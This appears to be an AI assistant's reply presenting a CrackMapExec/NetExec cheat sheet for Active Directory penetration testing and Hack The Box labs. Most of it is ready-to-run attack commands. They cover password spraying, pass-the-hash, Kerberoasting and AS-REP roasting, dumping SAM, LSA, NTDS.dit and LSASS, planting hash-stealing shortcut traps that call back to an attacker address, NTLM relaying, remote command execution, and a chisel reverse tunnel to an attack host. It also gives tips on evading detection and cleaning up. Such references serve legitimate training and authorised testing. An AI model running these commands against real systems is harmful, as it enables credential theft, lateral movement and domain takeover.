Here is the **Master CrackMapExec / NetExec Cheat Sheet**, meticulously organized and formatted for maximum readability and practical use during penetration tests and Hack The Box (HTB) engagements. 

*(Note: `cme` and `nxc` are interchangeable in these commands. NetExec (`nxc`) is the actively maintained fork of CrackMapExec and is highly recommended for modern environments).*

---


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "CrackMapExec"
  - "NetExec"
date: "2026-09-05"
status: complete
difficulty: master
---

# 🗡️ Master CrackMapExec / NetExec Cheat Sheet

> **🎯 Objective:** A comprehensive, quick-reference guide for enumerating, exploiting, and post-exploiting Windows and Linux environments using CrackMapExec (CME) or NetExec (NXC).

---

## 1. 🔌 Core Syntax & Connection

### Basic Structure
```bash
cme <protocol> <target> -u <user> -p <password>
cme <protocol> <target> -u <user> -H <NTLM_hash>
```

### Target Formats
- **Single IP:** `10.10.10.1`
- **CIDR Range:** `10.10.10.0/24`
- **Hostname/DNS:** `dc01.inlanefreight.htb`
- **File List:** `targets.txt` (one IP/hostname per line)

### Supported Protocols
`smb`, `winrm`, `mssql`, `ldap`, `ssh`, `rdp`, `ftp`

### Authentication Methods
| Scenario | Command Example |
|---|---|
| **Anonymous / Null Session** | `cme smb <target> -u '' -p ''` |
| **Domain Auth** | `cme smb <target> -u <user> -p '<pass>'` |
| **Local Auth** | `cme smb <target> -u <user> -p '<pass>' --local-auth` |
| **Pass-the-Hash (PtH)** | `cme smb <target> -u <user> -H <NTLM_HASH>` |
| **Kerberos (Requires FQDN)** | `cme smb <target> -u <user> -p '<pass>' -k` |
| **Kerberos (CCache)** | `cme smb <target> --use-kcache` |
| **Kerberos (AES Keys)** | `cme smb <target> -u <user> --aesKey <AES_128/AES_256>` |

---

## 2. ⚙️ Essential Global Flags

| Flag | Description |
|---|---|
| `--continue-on-success` | Keeps spraying/enumerating even after finding a valid credential. |
| `--no-bruteforce` | **Crucial:** When `-u` and `-p` are both files, maps User 1 → Pass 1, User 2 → Pass 2. Prevents accidental account lockouts. |
| `--local-auth` | Forces authentication against the local SAM database, not the domain. |
| `--port <PORT>` | Specifies a custom port for the protocol. |
| `--exec-method <METHOD>` | Command execution method (default: `wmiexec`. Options: `smbexec`, `atexec`). |
| `--amsi-bypass <FILE>` | Loads a custom AMSI bypass script before executing PowerShell. |

---

## 3. 🔍 Protocol-Specific Enumeration

### SMB Enumeration
```bash
cme smb <target> -u <user> -p '<pass>' --shares          # Enumerate share permissions
cme smb <target> -u <user> -p '<pass>' --disks           # Enumerate available drives (C:, D:, etc.)
cme smb <target> -u <user> -p '<pass>' --sessions        # Enumerate active network sessions (Requires Admin)
cme smb <target> -u <user> -p '<pass>' --loggedon-users  # Enumerate interactively logged-on users (Requires Admin)
cme smb <target> -u <user> -p '<pass>' --loggedon-users --loggedon-users-filter "admin" # Filter by username/regex
cme smb <target> -u <user> -p '<pass>' --computers       # Enumerate domain-joined computers (via LDAP)
cme smb <target> -u <user> -p '<pass>' --users           # Enumerate domain users
cme smb <target> -u <user> -p '<pass>' --rid-brute 5000  # Brute-force RIDs to find users/groups (Default: 4000)
cme smb <target> -u <user> -p '<pass>' --groups          # Enumerate domain groups & member counts
cme smb <target> -u <user> -p '<pass>' --groups "Administrators" # List members of a specific group
cme smb <target> -u <user> -p '<pass>' --local-groups    # Enumerate local groups on the target
cme smb <target> -u <user> -p '<pass>' --pass-pol        # Enumerate domain password policy
```

### LDAP Enumeration
```bash
cme ldap <target_fqdn> -u <user> -p '<pass>' --users                   # Enumerate enabled domain users
cme ldap <target_fqdn> -u <user> -p '<pass>' --groups                  # Enumerate domain groups
cme ldap <target_fqdn> -u <user> -p '<pass>' --password-not-required   # Find users with PASSWD_NOTREQD flag
cme ldap <target_fqdn> -u <user> -p '<pass>' --trusted-for-delegation  # Find users/computers with TRUSTED_FOR_DELEGATION
cme ldap <target_fqdn> -u <user> -p '<pass>' --admin-count             # Find objects with adminCount=1 (Protected groups)
cme ldap <target_fqdn> -u <user> -p '<pass>' --get-sid                 # Get domain SID
cme ldap <target_fqdn> -u <user> -p '<pass>' --gmsa                    # Enumerate Group Managed Service Account (gMSA) passwords
```

### RDP Enumeration
```bash
cme rdp <target> -u <user> -p '<pass>' --nla-screenshot      # Screenshot login prompt if NLA is disabled
cme rdp <target> -u <user> -p '<pass>' --screenshot          # Screenshot desktop if authentication succeeds
cme rdp <target> -u <user> -p '<pass>' --screentime 5        # Time (seconds) to wait for desktop image
cme rdp <target> -u <user> -p '<pass>' --res "1920x1080"     # Set screenshot resolution
```

---

## 4. 💥 Credential Harvesting & Attacks

### ASREPRoasting & Kerberoasting
```bash
# ASREPRoast (Users without Kerberos Pre-Auth)
cme ldap <target_fqdn> -u <user> -p '<pass>' --asreproast asrep.out
hashcat -m 18200 asrep.out /usr/share/wordlists/rockyou.txt --force

# Kerberoasting (Users with SPNs)
cme ldap <target_fqdn> -u <user> -p '<pass>' --kerberoasting kerb.out
hashcat -m 13100 kerb.out /usr/share/wordlists/rockyou.txt --force
```

### Stealing Hashes (Forced Authentication)
```bash
# 1. Deploy Slinky (.lnk) trap in writable shares
cme smb <target> -u <user> -p '<pass>' -M slinky -o SERVER=<YOUR_IP> NAME=important

# 2. Deploy Drop-SC (.searchConnector-ms) trap
cme smb <target> -u <user> -p '<pass>' -M drop-sc -o URL=\\\\<YOUR_IP>\\secret SHARE=IT-Tools FILENAME=secret

# 3. Listen with Responder
sudo responder -I tun0

# 4. Relay the captured hash (Target MUST have SMB Signing Disabled)
sudo ntlmrelayx.py -tf relay_targets.txt -smb2support --no-http

# 5. CLEANUP (Crucial for OPSEC)
cme smb <target> -u <user> -p '<pass>' -M slinky -o NAME=important CLEANUP=YES
cme smb <target> -u <user> -p '<pass>' -M drop-sc -o CLEANUP=True FILENAME=secret
```

---

## 5. ⚔️ Command Execution & Post-Exploitation

### Remote Command Execution
```bash
# Execute CMD via SMB
cme smb <target> -u <user> -p '<pass>' -x "whoami"

# Execute PowerShell via SMB
cme smb <target> -u <user> -p '<pass>' -X "Get-Process"

# Execute CMD via WinRM
cme winrm <target> -u <user> -p '<pass>' -x "whoami"

# Execute PowerShell via WinRM
cme winrm <target> -u <user> -p '<pass>' -X "Get-Process"

# Execute via SSH (Password)
cme ssh <target> -u <user> -p '<pass>' -x "id"

# Execute via SSH (Private Key)
cme ssh <target> -u <user> --key-file ~/.ssh/id_rsa -x "id"
```

### Extracting Secrets (Requires Admin/SYSTEM)
```bash
cme smb <target> -u <user> -p '<pass>' --sam    # Dump local SAM database
cme smb <target> -u <user> -p '<pass>' --lsa    # Dump LSA secrets
cme smb <target> -u <user> -p '<pass>' --ntds   # Dump NTDS.dit via DRSUAPI (Domain Controller)
cme smb <target> -u <user> -p '<pass>' --ntds vss # Dump NTDS.dit via VSS shadow copy
```

### LSASS Memory Dumping Modules
```bash
cme smb <target> -u <user> -p '<pass>' -M lsassy      # Dump LSASS via lsassy
cme smb <target> -u <user> -p '<pass>' -M procdump    # Dump LSASS via procdump
cme smb <target> -u <user> -p '<pass>' -M handlekatz  # Dump LSASS via handlekatz
cme smb <target> -u <user> -p '<pass>' -M nanodump    # Dump LSASS via nanodump (Evasive)
```

---

## 6. 📂 File Operations & Spidering

### Manual File Transfer
```bash
# Download a file from a remote share
cme smb <target> -u <user> -p '<pass>' --share <share_name> --get-file <remote_file> <local_file>

# Upload a file to a remote share (Requires WRITE permission)
cme smb <target> -u <user> -p '<pass>' --share <share_name> --put-file <local_file> <remote_file>
```

### Automated Spidering
```bash
# Search for a specific pattern in filenames
cme smb <target> -u <user> -p '<pass>' --spider <share_name> --pattern "txt"

# Search using Regular Expressions
cme smb <target> -u <user> -p '<pass>' --spider <share_name> --regex "pass|cred"

# Search INSIDE file contents (Combine with pattern/regex)
cme smb <target> -u <user> -p '<pass>' --spider <share_name> --content --regex "Encrypt"

# Spider Plus: Map all shares/files to JSON (Excludes noisy system shares)
cme smb <target> -u <user> -p '<pass>' -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL

# Spider Plus: Download ALL accessible files (Warning: Can be large/slow)
cme smb <target> -u <user> -p '<pass>' -M spider_plus -o READ_ONLY=false
```

---

## 7. 🌐 Pivoting: Proxychains & Chisel

### Method 1: Reverse Tunnel (Recommended - Bypasses Inbound Firewalls)
```bash
# 1. Attack Host: Start Chisel Server
chisel server --reverse

# 2. Target Host: Upload and run Chisel Client (via CME)
cme smb <target> -u <user> -p '<pass>' -x "C:\Windows\Temp\chisel.exe client <ATTACK_IP>:8080 R:socks"

# 3. Attack Host: Verify port 1080 is listening, then use Proxychains
sudo proxychains4 -q cme smb <INTERNAL_IP> -u <user> -p '<pass>' --shares
```

### Method 2: Forward Tunnel
```bash
# 1. Target Host: Start Chisel Server
cme smb <target> -u <user> -p '<pass>' -x "C:\Windows\Temp\chisel.exe server --socks5"

# 2. Attack Host: Connect as Client
sudo chisel client <TARGET_IP>:8080 socks

# 3. Attack Host: Use Proxychains
sudo proxychains4 -q cme smb <INTERNAL_IP> -u <user> -p '<pass>' --shares
```

---

## 8. 🛡️ Vulnerability Scanning Modules

```bash
cme smb <target> -M zerologon       # Check for CVE-2020-1472 (Zerologon)
cme smb <target> -M petitpotam      # Check for PetitPotam (PrinterBug abuse)
cme smb <target> -M ms17-010        # Check for EternalBlue (MS17-010)
cme smb <target> -u <user> -p '<pass>' -M nopac        # Check for CVE-2021-42278/42287 (noPAC/SamAccountName)
cme smb <target> -u <user> -p '<pass>' -M dfscoerce    # Check for DFSCoerce
cme smb <target> -u <user> -p '<pass>' -M shadowcoerce # Check for ShadowCoerce
```

---

## 9. 🧩 Popular Utility Modules

```bash
# Show options for any module
cme <protocol> -M <module_name> --options

# LAPS: Retrieve local admin passwords for computers the user can read
cme ldap <target_fqdn> -u <user> -p '<pass>' -M laps

# MAQ: Check Machine Account Quota (default is 10)
cme ldap <target_fqdn> -u <user> -p '<pass>' -M maq

# GPP: Find plaintext passwords in Group Policy Preferences
cme smb <target> -u <user> -p '<pass>' -M gpp_password
cme smb <target> -u <user> -p '<pass>' -M gpp_autologin

# KeePass: Discover and chain-attack KeePass databases
cme smb <target> -u <user> -p '<pass>' -M keepass_discover
cme smb <target> -u <user> -p '<pass>' -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH=<PATH>

# RDP: Enable or Disable RDP remotely
cme smb <target> -u <user> -p '<pass>' -M rdp -o ACTION=enable
```

---

## 10. 🗄️ CMEDB (Database) Commands

Access the database by typing `cmedb` in your terminal.

```text
> workspace list                  # List all workspaces
> workspace <name>                # Switch to a specific workspace
> proto smb                       # Access the SMB protocol database
> creds                           # Display all plaintext and hash credentials
> creds plaintext                 # Display only plaintext credentials
> creds hash                      # Display only hash credentials
> creds <username>                # Display credentials for a specific user
> creds add                       # Manually add a credential to the database
> creds remove                    # Manually remove a credential
> hosts                           # Display all enumerated computers/hosts
> shares                          # Display enumerated share information
> export creds detailed out.txt   # Export credentials to a file
> export shares detailed out.txt  # Export shares to a file
> export local_admins out.txt     # Export local admin mappings to a file
```

---

## 11. 📊 Output & Exporting Guide

### Understanding CME Colors
| Color / Symbol | Meaning |
|---|---|
| 🟢 **Green `[+]`** | Valid username and password/hash. |
| 🔴 **Red `[-]`** | Invalid username or password/hash (`STATUS_LOGON_FAILURE`). |
| 🟣 **Magenta `[-]`** | Valid credentials, but authentication blocked (e.g., `STATUS_PASSWORD_MUST_CHANGE`, `STATUS_ACCOUNT_DISABLED`). |
| 🟡 **`(Pwn3d!)`** | You are a local administrator or have high privileges over the target protocol. |

### Exporting Results
```bash
# Native JSON export (Note: Outputs single quotes, requires formatting)
cme smb <target> -u <user> -p '<pass>' --pass-pol --export $(pwd)/output.txt

# Format for jq usage
sed -i "s/'/\"/g" output.txt
cat output.txt | jq

# Fallback: Standard bash redirection (Works for any command)
cme smb <target> -u <user> -p '<pass>' --shares > shares_output.txt
```

---

## 🧠 Pro Tips & Rules of Thumb

1. **Always use `nxc` if available:** It is the actively maintained fork of CME and fixes many bugs while adding new features. The syntax is 100% identical.
2. **LDAP requires FQDN:** Commands like `--asreproast`, `--kerberoasting`, and LDAP enumeration will fail with an IP address. Add the FQDN to `/etc/hosts`.
3. **OPSEC Warning:** Modules like `slinky`, `drop-sc`, and `spider_plus` (with `READ_ONLY=false`) write files to disk. **Always clean up** using the module's `CLEANUP` option.
4. **Relay Requirements:** NTLM Relaying (`ntlmrelayx`) **only** works against targets with **SMB Signing Disabled**. Always run `--gen-relay-list` first.
5. **WMI Needs Admin:** Executing WMI queries (`--wmi`) or checking sessions/logged-on users typically requires local Administrator privileges on the target.

```

This master cheat sheet consolidates everything from the PDF into a highly actionable, copy-paste-ready format. Let me know if you want to expand on any specific section (like advanced WMI queries or deep-diving into a specific module)!